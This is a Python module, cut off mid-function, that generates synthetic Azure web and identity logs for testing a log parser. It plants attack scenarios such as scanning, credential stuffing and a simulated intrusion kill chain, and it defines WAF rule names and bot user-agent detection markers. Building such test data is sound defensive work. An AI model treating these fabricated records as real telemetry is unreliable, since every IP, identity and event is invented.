"""Synthetic Azure web estate, shaped exactly like the Event Hub stream.

Every line of ``baseline.jsonl`` and ``live.jsonl`` is one Event Hub message body: usually
``{"records": [...]}``, one in ten a bare JSON array (as in the user's sample), holding
diagnostic-settings records of the four web categories side by side:

* ``FrontDoorAccessLog`` (the classic/Standard hybrid keys of tests/fixtures/sample.json:
  numbers as strings, ``timeTaken`` in seconds, the port in ``requestUri``);
* ``FrontDoorWebApplicationFirewallLog`` (one row per matched rule, sharing the access row's
  ``trackingReference``; DRS 2.x anomaly-scoring rows plus a BLOCKING-949110 row; Bot Manager
  rows for good and unknown bots);
* ``GatewayLogs`` in both shapes: the native camelCase one (top-level ``callerIpAddress`` and
  ``correlationId``, nested ``lastError``, logged ``X-Azure-Ref``/``X-Forwarded-For`` headers)
  and the Log Analytics PascalCase one of the sample (no caller IP, no correlation id);
* ``AppServiceHTTPLogs`` for the origin side: requests forwarded by Front Door arrive from the
  AFD backend range, requests forwarded by API Management from the gateway VIP.

Records are batched in rough time order with a seeded arrival jitter (so a WAF row may come
before its access row), and a few bodies are delivered twice (Event Hub is at-least-once).

The estate (section 18.2 of DESIGN.md): a shop behind Front Door (``www.``, ``admin.`` with a
detection-mode WAF policy, ``api.`` in front of API Management, ``reports.`` in front of a
legacy App Service that also answers directly), an ASP.NET Web Forms portal on an IIS VM
(``portal.``), API partners calling the gateway directly, a mobile app, Googlebot, an uptime
monitor, health probes and Internet background noise. ``baseline_extras.jsonl`` and
``live_extras.jsonl`` hold the optional extra sources (Defender process events, Key Vault audit,
Entra audit and sign-ins, Graph activity) that let the kill chain of a simulated ARTEX-like
adaptive intrusion be followed past the web tier.

Baseline: 10 days of ordinary traffic plus two recurring actors (a slow daily scanner, a
credential-stuffing kit seen once). Live day: ordinary traffic plus sixteen planted attacks and
six benign look-alikes; ``expected.json`` says what each should produce, so the scenario tests
can assert outcomes rather than golden totals.

``generate_scale`` writes the large estate for the benchmark: hourly files, one record per
line, formatted straight to text (no dict per record), each file from its own seeded RNG so
any number of worker processes gives byte-identical output.

Nothing here imports the parser: the output is raw Azure-shaped JSON, and the parser is tested
against it.
"""
from __future__ import annotations

import base64
import gzip
import hashlib
import io
import json
import math
import random
import urllib.parse
import time
import uuid
from bisect import bisect_left
from dataclasses import asdict, dataclass, replace
from datetime import datetime, timedelta, timezone
from functools import lru_cache
from itertools import accumulate
from pathlib import Path
from typing import Sequence, TextIO

from .config import KILL_CHAIN

# ---------------------------------------------------------------------------------- the estate
SUB = "5f1c2b3a-0d4e-4f6a-9b8c-7d6e5f4a3b2c"
TENANT = "72f988bf-0000-4000-8000-c0ffee5e7a11"
AFD_RID = f"/SUBSCRIPTIONS/{SUB}/RESOURCEGROUPS/RG-SHOP-EDGE/PROVIDERS/MICROSOFT.CDN/PROFILES/contoso-fd"
APIM_RID = f"/SUBSCRIPTIONS/{SUB}/RESOURCEGROUPS/RG-SHOP-API/PROVIDERS/MICROSOFT.APIMANAGEMENT/SERVICE/"
APP_RID = f"/SUBSCRIPTIONS/{SUB}/RESOURCEGROUPS/RG-SHOP-WEB/PROVIDERS/MICROSOFT.WEB/SITES/"
KV_RID = f"/SUBSCRIPTIONS/{SUB}/RESOURCEGROUPS/RG-SHOP-SEC/PROVIDERS/MICROSOFT.KEYVAULT/VAULTS/"
AAD_RID = f"/tenants/{TENANT}/providers/Microsoft.aadiam"
AFD_ENDPOINT = "contoso-shop-h7c2d9e0f3a1b4c5.z01.azurefd.net"

WWW, ADMIN, API, REPORTS, PORTAL = (f"{h}.contoso-shop.test" for h in
                                    ("www", "admin", "api", "reports", "portal"))
SHOP_WEB, LEGACY, APIM_GW = ("shop-web.azurewebsites.net", "legacy-reports.azurewebsites.net",
                             "contoso-apim.azure-api.net")
PORTAL_ORIGIN = "portal-origin.contoso-shop.test"
ORDERS_API = "orders-api.azurewebsites.net"
APIM = "contoso-apim"
APIM_VIP = "20.50.10.10"
# host -> (WAF policy, policy mode, origin host, origin IP, App Service site or "apim" or "")
HOSTS: dict[str, tuple[str, str, str, str, str]] = {
    WWW: ("shop-waf", "prevention", SHOP_WEB, "20.40.1.10", "shop-web"),
    ADMIN: ("admin-waf", "detection", SHOP_WEB, "20.40.1.10", "shop-web"),
    API: ("shop-waf", "prevention", APIM_GW, APIM_VIP, "apim"),
    REPORTS: ("shop-waf", "prevention", LEGACY, "20.40.1.20", "legacy-reports"),
    PORTAL: ("shop-waf", "prevention", PORTAL_ORIGIN, "20.40.2.30", ""),
}
ORIGIN_IP = {h[2]: h[3] for h in HOSTS.values()}
SITE_HOST = {"shop-web": SHOP_WEB, "legacy-reports": LEGACY, "orders-api": ORDERS_API}
SITE_COMPUTER = {"shop-web": "RD0003FF4A1B2C", "legacy-reports": "RD0003FF7E8D9A",
                 "orders-api": "lw0sdlwk00042"}
POPS = ("LHR", "AMS", "FRA", "CDG", "DUB", "MAD", "SJC", "IAD", "SIN", "SYD")

# APIM: api -> {operation: (method, path template)}; "{id}" is filled in by the caller
APIS: dict[str, dict[str, tuple[str, str]]] = {
    "catalog": {"list-items": ("GET", "/catalog/items"), "get-item": ("GET", "/catalog/items/{id}")},
    "orders": {"list-orders": ("GET", "/orders"), "get-order": ("GET", "/orders/{id}"),
               "create-order": ("POST", "/orders"), "delete-order": ("DELETE", "/orders/{id}")},
    "auth": {"token": ("POST", "/auth/token")},
}
PRODUCT = {"mobile-app": "mobile", "partner-acme": "partners", "partner-initech": "partners",
           "partner-umbrella": "partners", "partner-globex": "partners",
           "internal-reporting": "internal", "unlimited": "unlimited"}

# Named actors (section 18.2). Residential clients come from a seeded pool that avoids every
# first octet used below, so a prefix like "ip:91.200.*" names one scenario only.
AFD_BACKEND = "147.243.0.0/16"
MONITOR_NET, MONITOR_IP = "192.0.2.240/28", "192.0.2.241"
PENTEST_IP = "192.0.2.10"
PARTNERS = {  # name -> (fixed IP, user agent, [(api, operation)])
    "partner-acme": ("198.51.100.40", "AcmeSync/2.3", [("orders", "list-orders")]),
    "partner-initech": ("198.51.100.41", "Initech-Connector/1.0", [("catalog", "list-items")]),
    "partner-umbrella": ("198.51.100.42", "UmbrellaBridge/5",
                         [("orders", "list-orders"), ("catalog", "list-items")]),
}
GLOBEX = ("partner-globex", "198.51.100.43", "GlobexConnector/1.0")
CURL = "curl/8.5.0"
MI_OID = "11111111-2222-4333-8444-555555555555"
MI_APPID = "a1b2c3d4-0000-4e5f-8a9b-0c1d2e3f4a5b"
PORTAL_APP = ("contoso-portal-app", "66666666-7777-4888-9999-000000000000")
PORTAL_APP_SP = "77777777-8888-4999-aaaa-bbbbbbbbbbbb"
REPORTING_APP = ("reporting-sync", "3e4f5a6b-7c8d-4e9f-a0b1-c2d3e4f5a6b7")
DEVICE = "web-iis01"
VAULT = "contoso-kv"
AZURE_MI_NET = "20.60.0"          # the managed identity's ordinary egress (Azure)

RESIDENTIAL_OCTETS = (2, 5, 24, 31, 37, 46, 49, 58, 60, 62, 68, 71, 73, 82, 86, 88, 92, 94, 96,
                      98, 101, 103, 107, 109, 112, 115, 118, 121, 124, 151, 174, 176, 178, 184,
                      188, 190, 197, 201, 210, 217)
NOISE_OCTETS = (36, 39, 42, 59, 61, 111, 117, 122, 175, 180, 183, 222)

# User agents and (synthetic) JA4 TLS fingerprints, one per client stack.
UA_CHROME = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
             "Chrome/131.0.0.0 Safari/537.36")
UA_EDGE = UA_CHROME + " Edg/131.0.0.0"
UA_SAFARI = ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) "
             "Version/18.1 Safari/605.1.15")
UA_FIREFOX = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0"
UA_IPHONE = ("Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 "
             "(KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1")
BROWSERS = ((UA_CHROME, "t13d1516h2_8daaf6152771_02713d6af862", 40),
            (UA_EDGE, "t13d1516h2_8daaf6152771_02713d6af862", 25),
            (UA_SAFARI, "t13d2014h2_a09f3c656075_14788d8d241b", 15),
            (UA_FIREFOX, "t13d1715h2_5b57614c22b0_3d5424432f57", 10),
            (UA_IPHONE, "t13d2014h2_a09f3c656075_14788d8d241b", 10))
UA_HEADLESS = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
               "HeadlessChrome/120.0.6099.71 Safari/537.36")
JA4_HEADLESS = "t13d1516h2_8daaf6152771_e5627efa2ab1"
JA4_PY = "t13d1812h1_85036bcba153_b26ce05bbdd6"
JA4_GO = "t13d1311h2_f57a46bbacb6_e7c285222651"
JA4_CURL = "t13d3112h2_e8f1e7e78f70_6bebaf5329ac"
UA_MOBILE_IOS = "ContosoShop/4.12.3 (iPhone; iOS 18.1; Scale/3.00)"
UA_MOBILE_ANDROID = "ContosoShop/4.12.3 (Android 14; Pixel 8)"
UA_MOBILE5 = ("ContosoShop/5.0.0 (iPhone; iOS 18.2; Scale/3.00)", "ContosoShop/5.0.0 (Android 15; Pixel 9)")
UA_GOOGLEBOT = "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
UA_NUCLEI = "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)"
UA_GO = "Go-http-client/1.1"
UA_ARTEX = "Mozilla/5.0 (compatible; ARTEX-agent/1.3)"
UA_HTTPX = "python-httpx/0.27.0"
UA_PYREQ_31, UA_PYREQ_32 = "python-requests/2.31.0", "python-requests/2.32.3"
UA_MONITOR = "Pingdom.com_bot_version_1.4_(http://www.pingdom.com/)"
UA_AGENT = "ShopAssist-Agent/1.0"
UA_PROBE, UA_ALWAYSON = "Edge Health Probe", "AlwaysOn"

DRS = "Microsoft_DefaultRuleSet-2.1-"
BLOCKING = DRS + "BLOCKING-949110"
RULES = {  # attack kind -> anomaly-scoring rule names (DRS 2.1)
    "sqli": (DRS + "SQLI-942100", DRS + "SQLI-942190"),
    "xss": (DRS + "XSS-941100", DRS + "XSS-941160"),
    "lfi": (DRS + "LFI-930100", DRS + "LFI-930110"),
    "rce": (DRS + "RCE-932100", DRS + "RCE-932115"),
    "viewstate": (DRS + "PROTOCOL-ATTACK-921110",),
    "webshell": (DRS + "MS-ThreatIntel-WebShells-99005006",),
}
BOT_GOOD = "Microsoft_BotManagerRuleSet-1.1-GoodBots-Bot200100"
BOT_UNKNOWN = "Microsoft_BotManagerRuleSet-1.1-UnknownBots-Bot300700"
_UNKNOWN_BOT_MARKERS = ("python-", "curl/", "go-http", "headlesschrome", "nuclei", "artex",
                        "wget/", "httpx")

LIVE_DAY = datetime(2026, 12, 14, tzinfo=timezone.utc)
HOUR_W = (1, 1, 1, 1, 1, 2, 3, 5, 7, 8, 8, 8, 8, 8, 8, 8, 8, 7, 7, 6, 5, 4, 3, 2)

# ------------------------------------------------------------------------------- small helpers


@lru_cache(maxsize=4096)
def _second(sec: int) -> str:
    return time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(sec))


def _iso(ts: float) -> str:
    """ISO-8601 UTC with 7 fractional digits, as Azure Monitor writes it."""
    t = int(ts * 10_000_000 + 0.5)
    sec, frac = divmod(t, 10_000_000)
    return f"{_second(sec)}.{frac:07d}Z"


def _uuid(rng: random.Random) -> str:
    """str(uuid.UUID(int=rng.getrandbits(128), version=4)) without the UUID object."""
    n = rng.getrandbits(128)
    n = (n & ~(0xF << 76) | (4 << 76)) & ~(0x3 << 62) | (0x2 << 62)
    h = f"{n:032x}"
    return f"{h[:8]}-{h[8:12]}-{h[12:16]}-{h[16:20]}-{h[20:]}"


def _stable_uuid(name: str) -> str:
    return str(uuid.uuid5(uuid.NAMESPACE_URL, name))


def _tref(rng: random.Random) -> str:
    """An 80-character, base64-looking trackingReference (= X-Azure-Ref)."""
    return base64.b64encode(rng.getrandbits(480).to_bytes(60, "big")).decode()


def _afd_ip(rng: random.Random) -> str:
    r = rng.random() * 65536          # one draw for both octets (hot in scale mode)
    return f"147.243.{int(r) >> 8}.{1 + int(r) % 254}"


def _uri(host: str, path: str, query: str) -> str:
    return f"https://{host}:443{path}?{query}" if query else f"https://{host}:443{path}"


@lru_cache(maxsize=1024)
def _bot_rule(ua: str) -> tuple[str, str] | None:
    """The Bot Manager row Front Door writes for this user agent (rule, action), if any."""
    low = ua.lower()
    if "googlebot" in low:
        return BOT_GOOD, "Allow"
    if low.startswith("curl/") or any(m in low for m in _UNKNOWN_BOT_MARKERS):
        return BOT_UNKNOWN, "Log"
    return None


def _attack(kind: str, var: str, value: str, *, block: bool = True) -> list[tuple[str, str, list]]:
    """WAF rows for one matched request: anomaly-scoring rows, plus the BLOCKING row when the
    score crosses the threshold (in detection mode the row still says Block)."""
    rows = [(r, "AnomalyScoring", [(var, value)]) for r in RULES[kind]]
    if block:
        rows.append((BLOCKING, "Block", []))
    return rows


def _pick(rng: random.Random, weighted: Sequence[tuple]) -> tuple:
    return rng.choices(weighted, weights=[w[-1] for w in weighted])[0]


def _hour_start(rng: random.Random, day: float) -> float:
    return day + rng.choices(range(24), weights=HOUR_W)[0] * 3600 + rng.uniform(0, 3600)


def _think(rng: random.Random) -> float:
    return min(60.0, 5.0 + rng.expovariate(1 / 15))


# ------------------------------------------------------------------------------- the Writer
# Random parts of each record are drawn by these helpers in a fixed order, so that Writer and
# ScaleWriter given the same RNG state produce the same record.

def _draw_afd(rng: random.Random) -> tuple[str, int, str]:
    r = rng.random()
    return _tref(rng), 1024 + int(r * 64512), POPS[int(r * 1_000_003) % len(POPS)]


def _origin_fields(host: str, origin: str | None, cache: str, path: str, query: str):
    """(backendHostname, originUrl, originIP, originName) for an AFD row; N/A when the request
    was not forwarded (origin "" or a cache hit)."""
    if origin is None:
        origin = HOSTS[host][2] if host in HOSTS else ""
    if not origin or cache in ("HIT", "REMOTE_HIT", "N/A"):
        return "", "N/A", "N/A", "N/A"
    oip = ORIGIN_IP.get(origin, "20.40.9.9")
    return f"{origin}:443", _uri(origin, path, query), oip, origin


class Writer:
    """Collects raw diagnostic records (in exactly the shapes of tests/fixtures/sample.json) and
    batches them into Event Hub bodies. Web records go to ``records``, extra-source records to
    ``extras`` (they are written to separate files)."""

    def __init__(self, rng: random.Random) -> None:
        self.rng = rng
        self.records: list[dict] = []
        self.extras: list[dict] = []

    # ---------------------------------------------------------------- Front Door access
    def afd(self, ts: float, *, ip: str, host: str, method: str, path: str, query: str = "",
            status: int = 200, ua: str, bytes_out: int, bytes_in: int = 600,
            socket_ip: str | None = None, ja4: str = "", origin: str | None = None,
            cache: str = "CONFIG_NOCACHE", error: str = "NoError", tls: str = "TLS 1.3",
            http: str = "2.0", latency_s: float = 0.05, referer: str = "") -> str:
        """Classic/Std hybrid keys as in the sample (numbers as strings, timeTaken in seconds,
        port in requestUri). Returns the trackingReference."""
        ref, port, pop = _draw_afd(self.rng)
        backend, ourl, oip, oname = _origin_fields(host, origin, cache, path, query)
        p = {"trackingReference": ref, "httpMethod": method, "httpVersion": http,
             "requestUri": _uri(host, path, query), "requestBytes": str(bytes_in),
             "responseBytes": str(bytes_out), "userAgent": ua, "clientIp": ip,
             "socketIp": socket_ip or ip, "clientPort": str(port), "timeTaken": f"{latency_s:.3f}",
             "securityProtocol": tls, "routingRuleName": host.split(".", 1)[0] + "-route",
             "rulesEngineMatchNames": [], "backendHostname": backend, "sentToOriginShield": False,
             "httpStatusCode": str(status), "httpStatusDetails": str(status), "pop": pop,
             "cacheStatus": cache, "hostName": host, "endpoint": AFD_ENDPOINT, "errorInfo": error,
             "originUrl": ourl, "originIP": oip, "originName": oname}
        if ja4:
            p["sslJA4"] = ja4
        if referer:
            p["referer"] = referer
        self.records.append({"time": _iso(ts), "resourceId": AFD_RID, "category": "FrontDoorAccessLog",
                             "operationName": "Microsoft.Cdn/Profiles/AccessLog/Write", "properties": p})
        return ref

    # ------------------------------------------------------------------ Front Door WAF
    def waf(self, ts: float, *, ref: str, ip: str, host: str, path: str, query: str = "",
            rule: str, action: str, mode: str = "prevention", policy: str = "shop-waf",
            matches: Sequence[tuple[str, str]] = (), socket_ip: str | None = None) -> None:
        port = self.rng.randint(1024, 65535)
        self.records.append({
            "time": _iso(ts), "resourceId": AFD_RID, "category": "FrontDoorWebApplicationFirewallLog",
            "operationName": "Microsoft.Cdn/Profiles/WebApplicationFirewallLog/Write",
            "properties": {"clientIP": ip, "clientPort": str(port), "socketIP": socket_ip or ip,
                           "requestUri": _uri(host, path, query), "ruleName": rule, "policy": policy,
                           "action": action, "host": host, "trackingReference": ref,
                           "policyMode": mode,
                           "details": {"matches": [{"matchVariableName": n[:100], "matchVariableValue": v[:100]}
                                                   for n, v in matches], "msg": "", "data": ""}}})

    # --------------------------------------------------------------- API Management
    def apim(self, ts: float, *, shape: str = "native", service: str = APIM, api: str,
             op: str, method: str, path: str, query: str = "", status: int = 200,
             backend_status: int | None = 200, sub: str = "", user: str = "", ip: str = "",
             xff: str = "", azure_ref: str = "", ua: str, error: str = "", error_source: str = "",
             bytes_out: int = 800, latency_ms: int = 60) -> None:
        """shape="native": camelCase properties + top-level callerIpAddress/correlationId/durationMs
        and a nested lastError; shape="la": the sample's PascalCase, no CallerIpAddress, no
        CorrelationId, masked Ocp-Apim-Subscription-Key header, small bodies (which the parser must
        drop)."""
        rec = _apim_record(self.rng, ts, shape, service, api, op, method, path, query, status,
                           backend_status, sub, user, ip, xff, azure_ref, ua, error, error_source,
                           bytes_out, latency_ms)
        self.records.append(rec)

    # ------------------------------------------------------------------ App Service
    def app(self, ts: float, *, site: str, host: str, cip: str, method: str, stem: str,
            query: str = "", status: int = 200, sub: str = "0", ua: str, bytes_out: int,
            bytes_in: int = 500, ms: int = 40, user: str = "-", cookie: str | None = None,
            referer: str = "") -> None:
        self.records.append({
            "time": _iso(ts), "resourceId": APP_RID + site, "category": "AppServiceHTTPLogs",
            "operationName": "Microsoft.Web/sites/AppServiceHTTPLogs/Write",
            "properties": {"CIp": cip, "ComputerName": SITE_COMPUTER.get(site, "RD0003FF000000"),
                           "Cookie": cookie, "CsBytes": bytes_in, "CsHost": host, "CsMethod": method,
                           "CsUriQuery": query or "-", "CsUriStem": stem, "CsUsername": user,
                           "Referer": referer or "-", "Result": "Success" if status < 400 else "Failure",
                           "ScBytes": bytes_out, "ScStatus": status, "ScSubStatus": sub,
                           "ScWin32Status": "0", "SPort": "443", "TimeTaken": ms, "UserAgent": ua}})

    # ------------------------------------------------------------- extra sources (13.9)
    def mde_proc(self, ts: float, *, device: str, parent: str, child: str, cmd: str,
                 grandparent: str = "", account: str = "iis apppool\\portal") -> None:
        """Defender XDR streaming shape [unverified field set; every field optional]."""
        dom, _, name = account.rpartition("\\")
        t = _iso(ts)
        self.extras.append({
            "time": t, "tenantId": TENANT, "operationName": "Publish",
            "category": "AdvancedHunting-DeviceProcessEvents",
            "properties": {
                "Timestamp": t, "DeviceId": hashlib.sha1(device.encode()).hexdigest(),
                "DeviceName": f"{device}.corp.contoso-shop.test", "ActionType": "ProcessCreated",
                "FileName": child, "FolderPath": "C:\\Windows\\System32\\" + child,
                "ProcessCommandLine": cmd, "InitiatingProcessFileName": parent,
                "InitiatingProcessCommandLine": parent + (' -ap "PortalPool"' if parent == "w3wp.exe" else ""),
                "InitiatingProcessParentFileName": grandparent, "AccountDomain": dom,
                "AccountName": name, "SHA256": hashlib.sha256(child.encode()).hexdigest(),
                "ReportId": self.rng.randint(1, 2**31)}})

    def kv(self, ts: float, *, vault: str, op: str, ip: str, oid: str = "", appid: str = "",
           name: str, status: int = 200) -> None:
        """Key Vault diagnostic AuditEvent."""
        rng = self.rng
        claim = {}
        if oid:
            claim["oid"] = oid
            claim["http://schemas.microsoft.com/identity/claims/objectidentifier"] = oid
        if appid:
            claim["appid"] = appid
        kind = "secrets" if op.startswith("Secret") else "keys" if op.startswith("Key") else "certificates"
        self.extras.append({
            "time": _iso(ts), "resourceId": KV_RID + vault.upper(), "operationName": op,
            "operationVersion": "7.4", "category": "AuditEvent",
            "resultType": "Success" if status < 400 else "Failure",
            "resultSignature": "OK" if status < 400 else "Forbidden", "resultDescription": "",
            "durationMs": str(rng.randint(3, 30)), "callerIpAddress": ip,
            "correlationId": _uuid(rng), "identity": {"claim": claim},
            "properties": {"id": f"https://{vault}.vault.azure.net/{kind}/{name}/{rng.getrandbits(128):032x}",
                           "clientInfo": "azsdk-net-Security.KeyVault.Secrets/4.6.0",
                           "httpStatusCode": status,
                           "requestUri": f"https://{vault}.vault.azure.net/{kind}/{name}/?api-version=7.4",
                           "isAccessPolicyMatch": True, "tlsVersion": "TLS1.2"}})

    def audit(self, ts: float, *, op: str, actor_upn: str = "", actor_app: str = "",
              actor_ip: str = "", target_id: str, target_name: str, target_type: str,
              actor_sp: str = "") -> None:
        """Entra AuditLogs (entraprint's shape)."""
        rng = self.rng
        if actor_upn:
            by = {"user": {"id": _stable_uuid(actor_upn), "userPrincipalName": actor_upn,
                           "displayName": actor_upn.split("@")[0], "ipAddress": actor_ip}}
        else:
            by = {"app": {"appId": actor_app, "displayName": None,
                          "servicePrincipalId": actor_sp or _stable_uuid("sp|" + actor_app),
                          "ipAddress": actor_ip}}
        self.extras.append({
            "time": _iso(ts), "resourceId": AAD_RID, "operationName": op, "operationVersion": "1.0",
            "category": "AuditLogs", "tenantId": TENANT, "resultSignature": "None", "durationMs": 0,
            "callerIpAddress": actor_ip, "correlationId": _uuid(rng), "identity": actor_upn or actor_app,
            "Level": 4,
            "properties": {
                "id": "Directory_" + _uuid(rng), "category": "ApplicationManagement",
                "correlationId": _uuid(rng), "result": "success", "resultReason": "",
                "activityDisplayName": op, "activityDateTime": _iso(ts)[:-1] + "+00:00",
                "loggedByService": "Core Directory", "operationType": "Update", "initiatedBy": by,
                "targetResources": [{"id": target_id, "displayName": target_name, "type": target_type,
                                     "modifiedProperties": [{"displayName": "KeyDescription",
                                                             "oldValue": "[]",
                                                             "newValue": "[\"[KeyIdentifier="
                                                             + _uuid(rng) + ",KeyType=Password]\"]"}]}],
                "additionalDetails": []}})

    def signin(self, ts: float, *, ip: str, upn: str, app: str, result: int, ua: str) -> None:
        """An interactive Entra sign-in (a reduced entraprint shape)."""
        rng = self.rng
        corr = _uuid(rng)
        self.extras.append({
            "time": _iso(ts), "resourceId": AAD_RID, "operationName": "Sign-in activity",
            "operationVersion": "1.0", "category": "SignInLogs", "tenantId": TENANT,
            "resultType": str(result), "resultSignature": "None", "durationMs": 0,
            "callerIpAddress": ip, "correlationId": corr, "identity": upn, "Level": 4,
            "properties": {"id": _uuid(rng), "createdDateTime": _iso(ts)[:-1] + "+00:00",
                           "userPrincipalName": upn, "userId": _stable_uuid(upn),
                           "appId": _stable_uuid("app|" + app), "appDisplayName": app,
                           "ipAddress": ip, "userAgent": ua, "clientAppUsed": "Browser",
                           "correlationId": corr, "isInteractive": True,
                           "resourceDisplayName": "Microsoft Graph",
                           "status": ({"errorCode": 0} if not result else
                                      {"errorCode": result, "failureReason": "Invalid username or password."}),
                           "conditionalAccessStatus": "notApplied"}})

    def graph(self, ts: float, *, ip: str, app: str, method: str, uri: str, status: int = 200,
              ua: str = "", sp: str = "") -> None:
        """MicrosoftGraphActivityLogs [unverified casing]."""
        rng = self.rng
        self.extras.append({
            "time": _iso(ts), "resourceId": AAD_RID, "operationName": "Microsoft Graph Activity",
            "operationVersion": "v1.0", "category": "MicrosoftGraphActivityLogs",
            "resultSignature": str(status),
            "properties": {"timeGenerated": _iso(ts), "location": "West Europe", "requestId": _uuid(rng),
                           "operationId": _uuid(rng), "apiVersion": "v1.0", "requestMethod": method,
                           "responseStatusCode": status, "tenantId": TENANT,
                           "durationMs": rng.randint(20, 400), "appId": app, "userId": "",
                           "servicePrincipalId": sp, "ipAddress": ip, "userAgent": ua,
                           "requestUri": "https://graph.microsoft.com/v1.0" + uri, "roles": "",
                           "scopes": "", "wids": ""}})

    # ------------------------------------------------------------------------ output
    def bodies(self, *, duplicate: int = 3, extras: bool = False) -> list[str]:
        """Records sorted by time with a small seeded jitter of arrival (<= 120 s, so cross-category
        order is not guaranteed), cut into bodies of 1-40 records; 1 body in 10 is a bare array,
        the rest {"records": [...]}; `duplicate` bodies are emitted twice (redelivery)."""
        rng = self.rng
        recs = self.extras if extras else self.records
        # time strings sort like times; the jitter is added to a parsed copy only for ordering
        keyed = sorted(((_parse_iso(r["time"]) + rng.random() * rng.choice((2.0, 10.0, 120.0)), i)
                        for i, r in enumerate(recs)))
        order = [recs[i] for _, i in keyed]
        bodies, i = [], 0
        while i < len(order):
            n = rng.randint(1, 40)
            chunk = order[i:i + n]
            bare = rng.random() < 0.1
            bodies.append(json.dumps(chunk if bare else {"records": chunk}, separators=(",", ":")))
            i += n
        for _ in range(duplicate if bodies else 0):     # at-least-once: replay a few messages
            j = rng.randrange(len(bodies))
            bodies.insert(min(len(bodies), j + rng.randint(1, 5)), bodies[j])
        return bodies

    def write(self, path: str | Path, *, duplicate: int = 3, extras: bool = False) -> Path:
        path = Path(path)
        with open(path, "w", encoding="utf-8", newline="\n") as fp:
            for b in self.bodies(duplicate=duplicate, extras=extras):
                fp.write(b)
                fp.write("\n")
        return path


@lru_cache(maxsize=65536)
def _parse_iso_sec(s: str) -> float:
    return datetime.strptime(s, "%Y-%m-%dT%H:%M:%S").replace(tzinfo=timezone.utc).timestamp()


def _parse_iso(s: str) -> float:
    return _parse_iso_sec(s[:19]) + int(s[20:27]) / 10_000_000


def _apim_record(rng, ts, shape, service, api, op, method, path, query, status, backend_status,
                 sub, user, ip, xff, azure_ref, ua, error, error_source, bytes_out, latency_ms) -> dict:
    url = f"https://{service}.azure-api.net{path}" + (f"?{query}" if query else "")
    backend_url = f"https://{ORDERS_API}/api{path}" + (f"?{query}" if query else "")
    backend_ms = max(1, latency_ms - 8) if backend_status is not None else 0
    ok = status < 400
    rid = APIM_RID + service
    if shape == "la":
        headers = {"Accept": "application/json", "User-Agent": ua, "Ocp-Apim-Subscription-Key": "****"}
        return {"time": _iso(ts), "resourceId": rid, "category": "GatewayLogs",
                "operationName": "Microsoft.ApiManagement/GatewayLogs",
                "properties": {
                    "ApiId": api, "ApimSubscriptionId": sub or None, "ApiRevision": "1",
                    "BackendId": "orders-backend", "BackendMethod": method,
                    "BackendProtocol": "HTTP/1.1", "BackendRequestBody": None,
                    "BackendRequestHeaders": {"Accept": "application/json", "Host": ORDERS_API},
                    "BackendResponseBody": "{\"items\":[]}" if backend_status else None,
                    "BackendResponseCode": backend_status,
                    "BackendResponseHeaders": {"Content-Type": "application/json"},
                    "BackendTime": backend_ms, "BackendUrl": backend_url if backend_status else None,
                    "Cache": "none", "CacheTime": 0, "ClientProtocol": "HTTP/1.1", "ClientTime": 3,
                    "ClientTlsVersion": "1.2", "Errors": None, "IsRequestSuccess": ok,
                    "LastErrorElapsed": 4 if error else None,
                    "LastErrorMessage": f"{error} detected" if error else None,
                    "LastErrorReason": error or None, "LastErrorScope": "product" if error else None,
                    "LastErrorSection": "inbound" if error else None,
                    "LastErrorSource": error_source or None, "Method": method, "OperationId": op,
                    "ProductId": PRODUCT.get(sub), "RequestBody": "{\"page\":1}" if method != "GET" else None,
                    "RequestHeaders": headers, "RequestSize": 180, "ResponseBody": "{\"ok\":true}",
                    "ResponseCode": status, "ResponseHeaders": {"Content-Type": "application/json"},
                    "ResponseSize": bytes_out, "TotalTime": latency_ms, "TraceRecords": None,
                    "Url": url, "UserId": user or None}}
    corr = _uuid(rng)
    headers = {"User-Agent": ua}
    if xff:
        headers["X-Forwarded-For"] = xff
    if azure_ref:
        headers["X-Azure-Ref"] = azure_ref
    p = {"method": method, "url": url, "responseCode": status, "responseSize": bytes_out,
         "cache": "none", "cacheTime": 0, "clientTime": 3, "requestSize": 420, "apiId": api,
         "operationId": op, "apimSubscriptionId": sub, "productId": PRODUCT.get(sub, ""),
         "userId": user, "apiRevision": "1", "clientProtocol": "HTTP/1.1", "clientTlsVersion": "1.2",
         "requestHeaders": headers}
    if backend_status is not None:
        p.update(backendMethod=method, backendUrl=backend_url, backendId="orders-backend",
                 backendProtocol="HTTP/1.1", backendResponseCode=backend_status, backendTime=backend_ms)
    else:
        p["backendResponseCode"] = 0
    if error:
        p["lastError"] = {"elapsed": 4, "source": error_source, "scope": "product",
                          "section": "inbound", "reason": error, "message": f"{error} detected"}
    return {"DeploymentVersion": "0.43.19203.17", "Level": 4 if ok else 3, "isRequestSuccess": ok,
            "time": _iso(ts), "operationName": "Microsoft.ApiManagement/GatewayLogs",
            "category": "GatewayLogs", "durationMs": latency_ms, "callerIpAddress": ip,
            "correlationId": corr, "location": "West Europe", "resourceId": rid, "properties": p}


# ------------------------------------------------------------------ composite requests
class Estate:
    """Writes whole requests as the estate logs them: the AFD row, its WAF rows, and the origin
    side (App Service row, or APIM row with an exact X-Azure-Ref join plus the APIM backend's
    App Service row). Also remembers which entities each planted scenario used."""

    def __init__(self, w: Writer, seed: int = 7) -> None:
        self.w = w
        self.rng = w.rng
        self.seed = seed
        self.planted: dict[str, set[str]] = {}

    def sub(self, name: str) -> random.Random:
        """A named sub-stream (DESIGN.md section 30): new randomness that leaves the main
        stream's draw sequence unchanged."""
        return random.Random(f"{self.seed}:{name}")

    def plant(self, name: str, *entities: str) -> None:
        self.planted.setdefault(name, set()).update(entities)

    def web(self, ts: float, ip: str, host: str, path: str, *, method: str = "GET", query: str = "",
            status: int = 200, ua: str, ja4: str = "", bytes_out: int = 12_000, bytes_in: int = 600,
            cache: str = "CONFIG_NOCACHE", waf: Sequence[tuple[str, str, list]] = (),
